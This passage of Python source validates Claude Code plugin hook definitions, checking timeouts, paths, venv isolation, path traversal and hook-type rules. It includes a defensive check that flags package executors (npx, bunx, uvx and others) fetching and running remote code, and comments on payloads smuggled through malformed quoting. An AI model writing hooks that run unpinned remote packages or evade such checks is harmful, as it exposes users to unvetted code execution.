        cmd_first_token.startswith("./")
        and "${CLAUDE_PLUGIN_ROOT}" not in command
        and "$CLAUDE_PLUGIN_ROOT" not in command
        and "${CLAUDE_PLUGIN_DATA}" not in command
        and "$CLAUDE_PLUGIN_DATA" not in command
    ):
        report.minor(
            f"Command uses relative path '{cmd_first_token}' without ${{CLAUDE_PLUGIN_ROOT}} — hook working directory is not guaranteed. Use ${{CLAUDE_PLUGIN_ROOT}}/... for reliability."
        )

    # Security warning for package executors running remote packages in hooks
    package_executors = {"npx", "bunx", "uvx", "pipx", "pnpx"}
    if cmd_first_token in package_executors:
        # Extract the package name from the rest of the command
        cmd_parts = command.strip().split()
        # Skip flags (--yes, -y, etc.) to find the package name
        pkg_name = None
        for part in cmd_parts[1:]:
            if not part.startswith("-"):
                pkg_name = part
                break
        if pkg_name and not pkg_name.startswith((".", "/", "${")):
            report.warning(
                f"Hook command uses {cmd_first_token} to execute remote package '{pkg_name}' — this downloads and runs code from a registry. Verify the package is trusted and consider pinning a version."
            )

    # Validate timeout if present (Claude Code hooks use seconds; default 600 for command)
    if "timeout" in hook:
        timeout = hook["timeout"]
        if not isinstance(timeout, (int, float)):
            report.major(f"'timeout' must be a number, got {type(timeout).__name__}")
        elif timeout <= 0:
            report.major("'timeout' must be positive")
        elif timeout > 10000:
            report.warning(
                f"Command hook timeout is {timeout}s — this looks like milliseconds. Hook timeouts are in SECONDS (default: 600 for command hooks)."
            )
        elif timeout > 600:
            report.warning(f"Command hook timeout is {timeout}s — exceeds default 600s")

    # Check for environment variable usage
    if "CLAUDE_ENV_FILE" in command:
        if event_name not in {"SessionStart", "Setup"}:
            report.major("CLAUDE_ENV_FILE is only available in SessionStart and Setup hooks")

    # Extract and validate every script referenced by this hook command.
    # Unlike the legacy extractor, this recognizes interpreter forms
    # (`python3 foo.py`), compound commands (`unset VAR; python3 foo.py`),
    # `uv run [--script]`, `${CLAUDE_PLUGIN_DATA}/.venv/bin/python foo.py`,
    # and `env python3 foo.py` — the extractor also reports the invocation_mode
    # which drives runtime-dep reconciliation and module-scope sys.exit checks.
    #
    # ``malformed_parts`` collects any simple command that ``shlex`` could not
    # tokenize (unbalanced quote, etc.). These land as MAJOR findings because
    # silent fallback would let an attacker-authored hook smuggle a script
    # past lint coverage via a deliberately malformed quote.
    malformed_parts: list[str] = []
    # In exec form the SCRIPT to lint lives in ``args`` (e.g. command="node",
    # args=["${CLAUDE_PLUGIN_ROOT}/x.js"]), not in ``command``. Pass the RAW
    # command string plus the exec-form ``args`` to the extractor so the
    # args-referenced script is lint-scanned. We pass the raw command (not the
    # synthesized command-plus-args string used by the portability checks above)
    # so the args are not folded in twice. For the args-only legacy form the raw
    # command is empty and ``args`` carries the whole argv (argv[0] is the exe).
    extract_command = hook["command"] if has_command else ""
    refs = extract_script_paths(
        extract_command,
        plugin_root,
        malformed_out=malformed_parts,
        args=args_val,
    )
    # TRDD-NS1XJNPH item 1: the 3f relative-path MINOR above only sees the
    # command's FIRST token (./x). An interpreter form (`bash hooks/pre.sh`)
    # has the interpreter as token 1 and a relative SCRIPT token later —
    # apply the same advisory to each extracted script path that is relative,
    # so the token's unresolvability is still surfaced (it no longer draws
    # the not-found MAJOR, which would be wrong — see the exists() branch).
    if (
        "${CLAUDE_PLUGIN_ROOT}" not in command
        and "$CLAUDE_PLUGIN_ROOT" not in command
        and "${CLAUDE_PLUGIN_DATA}" not in command
        and "$CLAUDE_PLUGIN_DATA" not in command
        and not cmd_first_token.startswith("./")
    ):
        for ref in refs:
            ref_token = str(ref.path)
            if not os.path.isabs(ref_token) and ".." not in Path(ref_token).parts:
                report.minor(
                    f"Command uses relative path '{ref_token}' without ${{CLAUDE_PLUGIN_ROOT}} — "
                    "hook working directory is not guaranteed. Use ${{CLAUDE_PLUGIN_ROOT}}/... "
                    "for reliability."
                )
    for malformed in malformed_parts:
        report.major(
            f"Hook command simple-command portion is unparseable (likely unbalanced quote): "
            f"{malformed!r}. Fix the quoting — the validator can only make a best-effort "
            "path guess and may miss malicious payloads smuggled inside the broken region."
        )

    # Antipattern: env-stripping that defeats isolation without providing any
    # replacement. Three patterns exist in the wild:
    #
    #   1. `unset VIRTUAL_ENV; python3 foo.py`
    #      → BAD. PSS v3.1.0 did exactly this, fell back to system python3 with
    #        no pycozo. The user explicitly sheds the project venv and then
    #        depends on ambient python3 having the deps.
    #
    #   2. `unset VIRTUAL_ENV; uv run --script foo.py`
    #      → LEGITIMATE. Defensive belt-and-suspenders — uv respects VIRTUAL_ENV
    #        by default and might try to sync into it; unsetting it forces uv
    #        to create its own script-scoped cache venv.
    #
    #   3. `unset VIRTUAL_ENV; ${CLAUDE_PLUGIN_DATA}/.venv/bin/python foo.py`
    #      → LEGITIMATE. Direct-invocation of a venv's python resolves sys.prefix
    #        from the binary path regardless of VIRTUAL_ENV, so unsetting it is
    #        redundant but harmless.
    #
    # Warn only on case 1 — the combination of env-stripping with a plain
    # interpreter fallback is the actual foot-gun.
    has_plain_python = any(ref.invocation_mode == "interpreter-python" for ref in refs)
    has_safer_python = any(ref.invocation_mode in ("uv-run-script", "uv-run-with", "venv-python") for ref in refs)
    if re.search(r"\bunset\s+VIRTUAL_ENV\b", command) and has_plain_python and not has_safer_python:
        report.warning(
            "Command runs `unset VIRTUAL_ENV` and then invokes a plain `python3` interpreter. "
            "Unsetting VIRTUAL_ENV removes the user's venv but leaves you depending on whatever "
            "`python3` resolves to on PATH — typically system Python with none of the project's "
            "dependencies. This is how PSS v3.1.0's UserPromptSubmit hook crashed. Isolate "
            "properly: `uv run --script` with PEP 723 metadata, or "
            "`${CLAUDE_PLUGIN_DATA}/.venv/bin/python` (its sys.prefix is resolved from the binary "
            "path, so VIRTUAL_ENV is ignored without needing to unset it)."
        )
    if re.search(r"\bunset\s+PYTHONPATH\b", command) and has_plain_python and not has_safer_python:
        report.warning(
            "Command runs `unset PYTHONPATH` before a plain `python3` invocation — by itself this "
            "does not provide meaningful isolation. Prefer `uv run --script` or direct-invocation "
            "of a venv's python binary."
        )
    for ref in refs:
        script_path = ref.path
        # Path-traversal check: verify the resolved script path does not escape
        # the plugin root. This catches cases the command-level regex misses —
        # e.g. a path that uses `..` via a pass-through wrapper or a script
        # that legitimately looks clean in the command string but whose
        # components resolve outside the plugin on the filesystem.
        if plugin_root is not None:
            try:
                plugin_root_resolved = plugin_root.resolve(strict=False)
                script_resolved = script_path.resolve(strict=False)
                # On Python 3.9+ Path.is_relative_to is available.
                if not script_resolved.is_relative_to(plugin_root_resolved):
                    # Only warn if the script path used an env var that SHOULD
                    # anchor it to the plugin root — external paths like
                    # ${CLAUDE_PROJECT_DIR}/... or bare /usr/... are legitimate.
                    # TRDD-K7UDCVTD: an operator spelling anchors to the root too.
                    cmd_original = _PLUGIN_ROOT_OPERATOR_RE.sub("${CLAUDE_PLUGIN_ROOT}", hook.get("command", ""))
                    if (
                        "${CLAUDE_PLUGIN_ROOT}" in cmd_original or "$CLAUDE_PLUGIN_ROOT" in cmd_original
                    ) and "CLAUDE_PROJECT_DIR" not in cmd_original:
                        report.warning(
                            f"Script path `{script_path}` resolves OUTSIDE the plugin root "
                            f"`{plugin_root_resolved}` via `..` segments — this breaks plugin "
                            f"isolation. If cross-plugin access is truly required, use "
                            f"${{CLAUDE_PROJECT_DIR}} to anchor the path at the project root "
                            f"instead, or document the dependency explicitly."
                        )
            except (OSError, ValueError):
                # Path resolution failed (e.g. permission error, invalid
                # filename) — the subsequent exists() check will catch any
                # truly broken paths. Don't surface noise here.
                pass
        if script_path.exists():
            # Pass the invocation mode so the +x check fires only for `direct`
            # (shebang) invocation — interpreter/uv/venv runs don't need it.
            validate_script(script_path, report, ref.invocation_mode)
            # Python-only: reconcile script third-party imports against the hook's
            # declared resolution path. Covered modes:
            #   - interpreter-python  (python3 foo.py)
            #   - uv-run-script       (uv run --script foo.py, PEP 723 metadata)
            #   - uv-run-with         (uv run --with pkg foo.py)
            #   - venv-python         (${CLAUDE_PLUGIN_DATA}/.venv/bin/python foo.py)
            #   - direct              (./foo.py — relies on shebang; SAME runtime
            #                          risk as interpreter-python because the
            #                          shebang resolves to an ambient python.
            #                          This is the pattern used when a hook
            #                          script is chmod +x and invoked directly.)
            #
            # For the `direct` mode we promote to `interpreter-python` semantics
            # for reconciliation purposes — the diagnosis and fix are identical.
            is_python_reconcilable = script_path.suffix.lower() == ".py" and ref.invocation_mode in (
                "interpreter-python",
                "uv-run-script",
                "uv-run-with",
                "venv-python",
                "direct",
            )
            if is_python_reconcilable:
                if ref.invocation_mode == "direct":
                    # Reconcile as if it were interpreter-python — the shebang
                    # resolves to whatever `python` / `python3` means on PATH.
                    ref = ScriptRef(
                        path=ref.path,
                        invocation_mode="interpreter-python",
                        simple_command=ref.simple_command,
                        explicit_deps=ref.explicit_deps,
                    )
                reconcile_python_runtime_deps(ref, plugin_root, hooks_json_data, report)
                # Module-scope sys.exit / raise SystemExit — any importer (including
                # the hook process itself, via module load) is killed on import.
                exit_lines = detect_module_scope_sys_exit(script_path)
                if exit_lines:
                    report.major(
                        f"{script_path.name} calls sys.exit()/exit()/raise SystemExit at MODULE "
                        f"scope (line(s): {exit_lines}) — the hook process will be killed at import "
                        f"time if the call path is reached. Move such exits inside a function "
                        f"guarded by `if __name__ == '__main__':` or raise ImportError instead."
                    )
        else:
            # Script path detected but doesn't exist — report only if the command
            # used a resolvable root (${CLAUDE_PLUGIN_ROOT}) or an absolute path.
            # Paths using ${CLAUDE_PROJECT_DIR} or ${CLAUDE_PLUGIN_DATA} are
            # resolved at runtime and may legitimately not exist during validation.
            # Use .get() + the args list: the args-only exec form
            # ({"type":"command","args":[...]}) has NO "command" key, so a direct
            # hook["command"] crashed with KeyError, and a runtime-resolved env var
            # may live in args rather than command. (audit MAJOR lsp #2)
            invocation = hook.get("command", "") + " " + " ".join(str(a) for a in hook.get("args", []))
            # TRDD-K7UDCVTD: a script reached through an operator spelling is left to
            # validate_xref too, which reports it as CRITICAL. Judged per script, so a
            # missing absolute path in the same command still gets its MAJOR here.
            left_to_xref = (
                plugin_root is not None
                and _PLUGIN_ROOT_OPERATOR_RE.search(hook.get("command", "")) is not None
                and script_path.is_relative_to(plugin_root)
            )
            # Suppress the MAJOR for any runtime-resolved root. Both the braced
            # (${VAR}) and bare ($VAR) spellings must be checked: _resolve_plugin_vars
            # substitutes BOTH forms of CLAUDE_PLUGIN_ROOT, so a hook written as
            # "$CLAUDE_PLUGIN_ROOT/scripts/foo.py" (no braces) gets its script path
            # resolved against plugin_root and then correctly detected as
            # nonexistent — but a braced-only suppressor would fire a false-positive
            # MAJOR on it. Mirror the four-clause guard at the relative-path check
            # above (the unbraced clauses were missing here). $CLAUDE_PLUGIN_DATA /
            # $CLAUDE_PROJECT_DIR are NOT statically substituted, but their bare
            # forms still belong in the suppressor for consistency and to cover the
            # args-only exec form where the placeholder lives in args.
            if (
                plugin_root
                and "${CLAUDE_PLUGIN_ROOT}" not in invocation
                and "$CLAUDE_PLUGIN_ROOT" not in invocation
                and "${CLAUDE_PLUGIN_DATA}" not in invocation
                and "$CLAUDE_PLUGIN_DATA" not in invocation
                and "$CLAUDE_PROJECT_DIR" not in invocation
                and "${CLAUDE_PROJECT_DIR}" not in invocation
                and not left_to_xref
            ):
                # TRDD-NS1XJNPH item 1: a BARE RELATIVE token (./hooks/pre.sh,
                # hooks/pre.sh) is UNRESOLVABLE, not MISSING — Claude Code runs
                # plugin hooks with cwd = the session's CURRENT directory (docs
                # hooks.md:416 "Handlers run in the current directory"; :601 the
                # ${CLAUDE_PLUGIN_ROOT} placeholder exists precisely because
                # relative paths are resolved "regardless of the working
                # directory" — cwd follows Claude and may be a worktree), so the
                # token does not statically resolve against the plugin tree and
                # a plugin_root join would manufacture a resolution CPV cannot
                # verify (an FN in the dangerous direction). The existing
                # relative-path MINOR already tells the author the real problem;
                # only a RESOLVABLE root (a literal absolute path —
                # ${CLAUDE_PLUGIN_ROOT} was already substituted to one during
                # extraction) gets the not-found MAJOR. Review R12: if a future
                # CC ever honors plugin-relative resolution, this suppression
                # demotes rather than deletes (the MINOR keeps it visible) —
                # re-check the doc cite before widening this family further.
                # Cite provenance (R13): docs_dev/cc-docs-20260929/ is
                # gitignored — re-derive the text from
                # https://code.claude.com/docs/en/hooks.md (raw .md form,
                # line-anchored the same way).
                raw_token = str(script_path)
                if not os.path.isabs(raw_token):
                    # BARE RELATIVE token: UNRESOLVABLE at runtime (hook cwd is
                    # the PROJECT dir), never "missing". The relative-path
                    # MINOR (3f, above) already tells the author the real
                    # problem. When the token provably matches a file under
                    # the plugin root, upgrade the MINOR's text to name the
                    # exact fix — the ambiguity is provable there.
                    if _relative_token_matches_plugin_file(script_path, plugin_root):
                        report.minor(
                            f"Script token '{raw_token}' matches a file in the plugin "
                            f"({plugin_root / raw_token}), but hook commands run with the "
                            "project directory as cwd, so a relative path does NOT resolve "
                            f"against the plugin. Did you mean ${{CLAUDE_PLUGIN_ROOT}}/{raw_token.lstrip('./')}?"
                        )
                else:
                    report.major(f"Script not found: {script_path}")

    return True


def validate_prompt_hook(
    hook: dict[str, Any],
    event_name: str,
    report: ValidationReport,
) -> bool:
    """Validate a prompt-type hook."""
    if "prompt" not in hook:
        report.critical("Prompt hook missing required 'prompt' field")
        return False

    prompt = hook["prompt"]
    if not isinstance(prompt, str):
        report.critical(f"'prompt' must be a string, got {type(prompt).__name__}")
        return False

    if not prompt.strip():
        report.critical("'prompt' cannot be empty")
        return False

    # Prompt hooks are most useful for Stop/SubagentStop
    if event_name not in {
        "Stop",
        "SubagentStop",
        "UserPromptSubmit",
        "PreToolUse",
        "PermissionRequest",
    }:
        report.info(f"Prompt hooks for {event_name} may not be as effective as command hooks")

    # Check for $ARGUMENTS placeholder
    if "$ARGUMENTS" not in prompt:
        report.info("Prompt doesn't contain $ARGUMENTS placeholder (input JSON will be appended automatically)")

    # Snapshot blocking-finding count so the per-hook PASSED can be suppressed
    # if the optional model/timeout checks below add a MAJOR/MINOR for this hook
    # (a green "Prompt: ..." PASSED must not coexist with a finding for the same
    # hook).
    blocking_before = sum(1 for res in report.results if res.level in {"MAJOR", "MINOR"})

    # Validate optional model field
    if "model" in hook:
        if not isinstance(hook["model"], str) or not hook["model"].strip():
            report.major("Prompt hook 'model' must be a non-empty string")

    # Validate timeout if present (seconds; default 30 for prompt hooks per hooks.md L2147).
    # CPV-P2-m1: prompt hook default is 30s. A timeout > 300s is already 10× the
    # spec default and usually indicates a misconfiguration (e.g., user meant
    # milliseconds). The absurd-looking ">10000" check below was unreachable
    # because it came after "> 600"; we now order the checks so each branch is
    # actually reachable: millisecond-likely > very-long > suspiciously-long.
    if "timeout" in hook:
        timeout = hook["timeout"]
        if not isinstance(timeout, (int, float)):
            report.major(f"'timeout' must be a number, got {type(timeout).__name__}")
        elif timeout <= 0:
            report.major("'timeout' must be positive")
        elif timeout > 10000:
            # Almost certainly someone typed milliseconds — 10000s = 2.7 hours.
            report.warning(
                f"Prompt hook timeout is {timeout}s — this looks like milliseconds. Hook timeouts are in SECONDS (default: 30 for prompt hooks)."
            )
        elif timeout > 600:
            report.warning(f"Prompt hook timeout is {timeout}s — exceeds 600s")
        elif timeout > 300:
            # CPV-P2-m1: prompt default is 30s; >10× is suspicious. MINOR nudge,
            # not a block — a legitimate long-running analysis prompt is possible.
            report.minor(
                f"Prompt hook timeout is {timeout}s — more than 10× the 30s default "
                "(hooks.md L2147). Confirm this is intentional."
            )

    # Emit the per-hook PASSED only AFTER all sub-checks, and only if the
    # optional model/timeout validation above did not add a MAJOR/MINOR for this
    # hook — otherwise a contradictory green "Prompt: ..." PASSED line would sit
    # alongside the finding in --verbose output.
    blocking_after = sum(1 for res in report.results if res.level in {"MAJOR", "MINOR"})
    if blocking_after == blocking_before:
        report.passed(f"Prompt: {prompt[:60]}...")
    return True


def validate_http_hook(
    hook: dict[str, Any],
    event_name: str,
    report: ValidationReport,
) -> bool:
    """Validate an HTTP-type hook (v2.1.63+: POST JSON to a URL)."""
    if "url" not in hook:
        report.critical("HTTP hook missing required 'url' field")
        return False

    url = hook["url"]
    if not isinstance(url, str):
        report.critical(f"HTTP hook 'url' must be a string, got {type(url).__name__}")
        return False

    url_stripped = url.strip()
    if not url_stripped:
        report.critical("HTTP hook 'url' cannot be empty")
        return False

    # Basic URL validation — must start with http:// or https://
    if not url_stripped.startswith(("http://", "https://")):
        report.major(f"HTTP hook 'url' should start with http:// or https://, got: {url_stripped[:40]}")

    # Validate optional headers field
    if "headers" in hook:
        headers = hook["headers"]
        if not isinstance(headers, dict):
            report.major(f"HTTP hook 'headers' must be an object, got {type(headers).__name__}")
        else:
            for k, v in headers.items():
                if not isinstance(v, str):
                    report.major(f"HTTP hook header '{k}' value must be a string")

    # Validate optional allowedEnvVars field (list of env var names for header interpolation)
    if "allowedEnvVars" in hook:
        allowed = hook["allowedEnvVars"]
        if not isinstance(allowed, list):
            report.major(f"HTTP hook 'allowedEnvVars' must be an array, got {type(allowed).__name__}")
        elif not all(isinstance(v, str) for v in allowed):
            report.major("HTTP hook 'allowedEnvVars' must contain only strings")

    # Validate timeout if present (seconds)
    # Latency-sensitive events block user interaction: UserPromptSubmit and
    # PreToolUse run synchronously on the critical path, so a slow HTTP hook
    # here degrades every interaction. Warn on generous timeouts for those.
    # (This is the sole reason validate_http_hook takes `event_name` — without
    # it the parameter would be dead weight.)
    LATENCY_SENSITIVE_EVENTS = {
        "UserPromptSubmit",
        "PreToolUse",
        "PermissionRequest",
        "SessionStart",
    }
    if "timeout" in hook:
        timeout = hook["timeout"]
        if not isinstance(timeout, (int, float)):
            report.major(f"HTTP hook 'timeout' must be a number, got {type(timeout).__name__}")
        elif timeout <= 0:
            report.major("HTTP hook 'timeout' must be positive")
        elif timeout > 600:
            report.warning(f"HTTP hook timeout is {timeout}s — exceeds 600s")
        elif event_name in LATENCY_SENSITIVE_EVENTS and timeout > 5:
            report.warning(
                f"HTTP hook on '{event_name}' has a {timeout}s timeout — this event "
                f"blocks user interaction, so every invocation can stall for up to "
                f"{timeout}s on a slow/failing endpoint. Consider `async: true` or "
                f"a shorter timeout (<= 5s)."
            )

    report.passed(f"HTTP hook URL: {url_stripped[:60]}")
    return True


def validate_mcp_tool_hook(
    hook: dict[str, Any],
    event_name: str,  # noqa: ARG001 — kept for symmetry with validate_http_hook
    report: ValidationReport,
) -> bool:
    """Validate an mcp_tool-type hook (v2.1.118+: invoke a tool on a connected MCP server).

    Required fields per hooks.md:
      - server (string) — name of an already-connected MCP server
      - tool   (string) — name of a tool exposed by that server

    Optional fields:
      - input (object) — argument map; supports ${tool_input.<field>} substitution
                         from the hook's JSON input.

    Cross-server resolution (verifying `server` matches a configured MCP server)
    is left to the cross-source validator since hooks may be declared in
    settings.json or hooks.json with different visibility into the MCP map.
    """
    missing: list[str] = []
    for field_name in ("server", "tool"):
        if field_name not in hook:
            missing.append(field_name)
    if missing:
        report.critical(
            f"mcp_tool hook missing required field(s): {', '.join(missing)}. "
            "Required: server (MCP server name), tool (tool name)."
        )
        return False

    server = hook["server"]
    tool = hook["tool"]
    if not isinstance(server, str) or not server.strip():
        report.critical(f"mcp_tool hook 'server' must be a non-empty string, got {type(server).__name__}")
        return False
    if not isinstance(tool, str) or not tool.strip():
        report.critical(f"mcp_tool hook 'tool' must be a non-empty string, got {type(tool).__name__}")
        return False

    # Optional input map — must be an object if present.
    if "input" in hook:
        input_val = hook["input"]
        if not isinstance(input_val, dict):
            report.major(f"mcp_tool hook 'input' must be an object, got {type(input_val).__name__}")

    report.passed(f"mcp_tool hook: {server}/{tool}")
    return True


def validate_single_hook(
    hook: Any,
    event_name: str,
    plugin_root: Path | None,
    report: HookValidationReport,
    hooks_json_data: dict[str, Any] | None = None,
) -> bool:
    """Validate a single hook definition."""
    if not isinstance(hook, dict):
        report.critical(f"Hook must be an object, got {type(hook).__name__}")
        return False

    # Type is required
    if "type" not in hook:
        report.critical("Hook missing required 'type' field")
        return False

    hook_type = hook["type"]
    if hook_type not in VALID_HOOK_TYPES:
        report.critical(f"Invalid hook type: '{hook_type}'. Valid types: {sorted(VALID_HOOK_TYPES)}")
        return False

    # Validate hook type is allowed for this event.
    #
    # The hooks spec (https://code.claude.com/docs/en/hooks) restricts hook
    # TYPES per event in EXACTLY ONE place: SessionStart and Setup fire before
    # MCP servers connect, so they accept ONLY `command` and `mcp_tool`. No
    # other event documents a per-type restriction — prompt/agent hooks are
    # implicitly permitted on every other event. We therefore BLOCK (CRITICAL)
    # only the spec-documented SessionStart/Setup case; for the lifecycle /
    # notification events in COMMAND_ONLY_EVENTS we emit a non-blocking WARNING
    # (an advisory that prompt/agent there is unusual / likely less effective),
    # because rejecting a spec-permitted shape would be a false-positive INVALID
    # verdict. Verified against the authoritative spec 2026-05-25.
    if event_name in COMMAND_STRICT_EVENTS and hook_type not in {"command", "mcp_tool"}:
        # Tier 3 — SessionStart and Setup fire BEFORE MCP servers connect, so they
        # only accept `command` and `mcp_tool` hook types. `mcp_tool` will report
        # "not connected" on first run; this is documented.
        hook_path_str = report.hook_path
        report.critical(
            f"Event '{event_name}' only supports 'command' and 'mcp_tool' hooks, not '{hook_type}'. "
            "Per the hooks spec, http/prompt/agent hooks fire after MCP servers connect and so are not supported here.",
            hook_path_str,
        )
    elif hook_type in {"prompt", "agent"} and event_name in COMMAND_ONLY_EVENTS:
        # Tier 2 — a SPEC VIOLATION, not a nudge. hooks.md "Prompt-based hooks"
        # lists these events as supporting command/http/mcp_tool but NOT
        # prompt/agent, and the v2.1.142 changelog confirms Claude Code rejects
        # the config at LOAD time ("use a command-type hook instead"). A config
        # the runtime refuses to load is broken → CRITICAL (this restores the
        # behavior pinned by tests/test_v2_1_142_changelog.py; an earlier change
        # wrongly downgraded it to a non-blocking WARNING on the false premise
        # that only SessionStart/Setup restrict types).
        hook_path_str = report.hook_path
        report.critical(
            f"Event '{event_name}' only supports 'command', 'http', and 'mcp_tool' hooks, not '{hook_type}'. "
            "Claude Code rejects a prompt/agent hook on this event at load time (v2.1.142): "
            "use a 'command'-type hook instead.",
            hook_path_str,
        )
    elif hook_type == "agent" and event_name in HOOK_EVENTS_NO_AGENT:
        # Tier 1b — CC v2.1.280, hooks.md: PermissionRequest supports command,
        # http, mcp_tool and prompt but NOT agent hooks; Claude Code skips an
        # agent hook there and shows an error. The plugin still loads, but the
        # hook is dead config that never runs → MAJOR (not CRITICAL: no load
        # failure). The shared matrix lives in cpv_validation_common.
        report.major(
            f"Event '{event_name}' does not support 'agent' hooks — Claude Code skips them and shows an "
            "error (v2.1.280). Use a 'command', 'http', 'mcp_tool' or 'prompt' hook instead.",
            report.hook_path,
        )

    # Validate async / asyncRewake — both are COMMAND-hook-only fields per the
    # hooks spec (they appear only in the "Command hook fields" table; http,
    # mcp_tool, prompt and agent hooks do NOT support them). The single
    # type-validity gate for `async` lives in the `"async" in hook` block below
    # (deduplicated — there used to be a second, contradictory check here that
    # wrongly allowed `async` on http). `asyncRewake` (which implies async) is
    # gated here.
    if "asyncRewake" in hook:
        rewake_val = hook.get("asyncRewake")
        hook_path_str = report.hook_path
        if hook_type != "command":
            report.major(
                f"'asyncRewake' is only supported on 'command' hooks, not '{hook_type}' hooks. "
                "Per the hooks spec, async/asyncRewake are command-hook fields only.",
                hook_path_str,
            )
        elif rewake_val is True and hook.get("async") is False:
            # asyncRewake implies async — `async: false` contradicts it.
            report.minor(
                "'asyncRewake: true' implies 'async: true' — 'async: false' contradicts it "
                "and the hook will still run in the background.",
                hook_path_str,
            )

    # Validate based on type
    if hook_type == "command":
        if not validate_command_hook(hook, event_name, plugin_root, report, hooks_json_data):
            return False
    elif hook_type == "http":
        if not validate_http_hook(hook, event_name, report):
            return False
    elif hook_type == "mcp_tool":
        if not validate_mcp_tool_hook(hook, event_name, report):
            return False
    elif hook_type == "prompt":
        if not validate_prompt_hook(hook, event_name, report):
            return False
    elif hook_type == "agent":
        # Agent hooks: require prompt, support model and timeout
        hook_path_str = report.hook_path
        if "prompt" not in hook:
            report.critical(
                "Agent hook missing required 'prompt' field",
                hook_path_str,
            )
        elif not isinstance(hook["prompt"], str) or not hook["prompt"].strip():
            report.major(
                "Agent hook 'prompt' must be a non-empty string",
                hook_path_str,
            )
        # Validate optional model field
        if "model" in hook:
            if not isinstance(hook["model"], str) or not hook["model"].strip():
                report.major("Agent hook 'model' must be a non-empty string", hook_path_str)
        # Agent hooks have a default timeout of 60s
        if "timeout" in hook:
            timeout = hook["timeout"]
            if not isinstance(timeout, (int, float)):
                report.major("Agent hook 'timeout' must be a number (seconds)", hook_path_str)
            elif timeout <= 0:
                report.major("Agent hook 'timeout' must be positive", hook_path_str)
            elif timeout > 600:
                report.minor("Agent hook timeout exceeds 10 minutes", hook_path_str)

    # Validate statusMessage field (common to all hook types)
    if "statusMessage" in hook:
        if not isinstance(hook["statusMessage"], str):
            report.major("'statusMessage' must be a string")

    # Validate 'once' field (only valid in skill hooks)
    if "once" in hook:
        once = hook["once"]
        if not isinstance(once, bool):
            report.major(f"'once' must be a boolean, got {type(once).__name__}")
        else:
            report.info("'once' field detected (only works in skill-defined hooks)")

    # Validate 'continueOnBlock' field — v2.1.139, PostToolUse-only.
    # Per the changelog: "set to true to feed the hook's rejection reason
    # back to Claude and continue the turn". PostToolUseFailure shares the
    # same event lineage (fires INSTEAD of PostToolUse on tool error) so
    # the field is honoured there too.
    if "continueOnBlock" in hook:
        cob_val = hook["continueOnBlock"]
        if not isinstance(cob_val, bool):
            report.critical(
                f"'continueOnBlock' must be a boolean, got {type(cob_val).__name__} "
                "(v2.1.139: PostToolUse-only config that feeds the rejection reason "
                "back to Claude and continues the turn)"
            )
        elif event_name not in ("PostToolUse", "PostToolUseFailure"):
            report.minor(
                f"'continueOnBlock' is only meaningful on 'PostToolUse' / "
                f"'PostToolUseFailure' events (v2.1.139). It is silently ignored "
                f"on '{event_name}' — remove the field or move the hook to a "
                "PostToolUse event."
            )

    # Validate 'async' field — COMMAND-hook-only per the hooks spec (it appears
    # only in the "Command hook fields" table; http/mcp_tool/prompt/agent hooks
    # do NOT support it). This is the SINGLE source of truth for async type
    # validity — the redundant, contradictory check that previously also lived
    # in the event-gating region above (and wrongly allowed `async` on http) was
    # removed. A non-command hook declaring `async` is an invalid shape, so it
    # blocks (MAJOR), consistent with the asyncRewake gate above.
    if "async" in hook:
        async_val = hook["async"]
        if not isinstance(async_val, bool):
            report.major(f"'async' must be a boolean, got {type(async_val).__name__}")
        elif hook_type != "command":
            report.major(
                f"'async' is only supported on 'command' hooks, not '{hook_type}' hooks. "
                "Per the hooks spec, async/asyncRewake are command-hook fields only."
            )

    # Validate 'model' field — only valid on prompt/agent hooks
    if "model" in hook and hook_type not in ("prompt", "agent"):
        report.minor(f"'model' field is only valid on prompt/agent hooks, not '{hook_type}' hooks")

    # Validate 'shell' field — only valid on command hooks, values: "bash" or "powershell"
    if "shell" in hook:
        shell_val = hook["shell"]
        if hook_type != "command":
            report.minor(f"'shell' field is only valid on command hooks, not '{hook_type}' hooks")
        elif not isinstance(shell_val, str):
            report.major(f"'shell' must be a string, got {type(shell_val).__name__}")
        elif shell_val not in ("bash", "powershell"):
            report.major(f"'shell' must be 'bash' or 'powershell', got '{shell_val}'")

    # Validate 'if' field — only valid on tool events (PreToolUse, PostToolUse, PostToolUseFailure)
    if "if" in hook:
        if_val = hook["if"]
        if not isinstance(if_val, str):
            report.major(f"'if' must be a string (permission rule syntax), got {type(if_val).__name__}")
        elif event_name and event_name not in {
            "PreToolUse",
            "PostToolUse",
            "PostToolUseFailure",
            "PermissionRequest",
            "PermissionDenied",
        }:
            report.warning(
                f"'if' field is designed for tool events (PreToolUse, PostToolUse, etc.), not '{event_name}'"
            )

    # Check for unknown fields — warn but don't block, as custom fields
    # may be consumed by plugin scripts or external tooling
    known_hook_fields = {
        "type",
        "command",
        "prompt",
        "url",  # HTTP hooks (v2.1.63+)
        "headers",  # HTTP hooks (v2.1.63+)
        "allowedEnvVars",  # HTTP hooks — env vars for header interpolation
        "model",
        "timeout",
        "async",
        "asyncRewake",  # v2.1.98+ — background hook, wakes Claude on exit code 2 (implies async)
        "matcher",
        "statusMessage",
        "once",
        "description",
        "if",  # v2.1.85 — conditional execution using permission rule syntax
        "shell",  # v2.1.84 — "bash" (default) or "powershell" (Windows)
        "args",  # v2.1.139 — exec-form command hooks (validated in validate_command_hook)
        "server",  # mcp_tool hooks (required; validated in validate_mcp_tool_hook)
        "tool",  # mcp_tool hooks (required; validated in validate_mcp_tool_hook)
        "input",  # mcp_tool hooks (optional argument map; validated in validate_mcp_tool_hook)
        "continueOnBlock",  # v2.1.139 — PostToolUse-only (validated below in this function)
    }
    for key in hook:
        if key not in known_hook_fields:
            report.warning(
                f"Unknown hook field '{key}' — not part of the Claude Code hook spec. If used by plugin scripts, consider documenting it."
            )

    return True


# ---------------------------------------------------------------------------
# Parallel per-hook scan (task #384)
# ---------------------------------------------------------------------------
#
# A hooks.json can declare many hooks under many events × matcher blocks.
# Each leaf hook is validated independently — `validate_single_hook` does not
# share mutable state with sibling hooks beyond reading the parsed JSON for
# cross-event reconciliation (e.g. SessionStart venv-setup detection). The
# heavy work per hook is in `validate_command_hook` → `validate_script` →
# subprocess-based linters (bash/ruff/jshint) plus Python AST walks for
# import reconciliation. For a plugin with N hooks, serial = N×(subprocess +
# AST). Running them through `parallel_scan` (ProcessPoolExecutor) collapses
# that to ceil(N / workers) × (single-hook cost).
#
# The per-task work-unit is a frozen dataclass — pickleable, hashable, and
# carries everything `scan_one_hook` needs: the hook dict, its event, its
# enclosing hooks.json data (for cross-event lookups), the plugin root, and
# the hooks.json file path string (used for `report.hook_path` attribution).
#
